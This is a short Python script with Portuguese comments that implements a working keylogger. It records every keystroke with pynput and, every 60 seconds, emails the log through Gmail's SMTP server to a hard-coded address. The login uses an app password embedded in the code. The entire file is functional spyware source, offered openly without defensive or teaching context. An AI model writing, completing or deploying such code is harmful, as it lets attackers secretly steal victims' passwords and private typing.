from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

# Configurações do e-mail
EMAIL_ORIGEM = "email@gmail.com"
EMAIL_DESTINO = "email@gmail.com"
SENHA_EMAIL = "wxee vdxg lkws lbyi"

log = ""

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

    # Agendar o envio do e-mail a cada 60 segundos
    Timer(60, enviar_email).start()

def  on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += " [<] "
        else:
            pass # Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático

with keyboard.Listener(on_press=on_press) as listener:
    log = ""
    enviar_email()
    listener.join()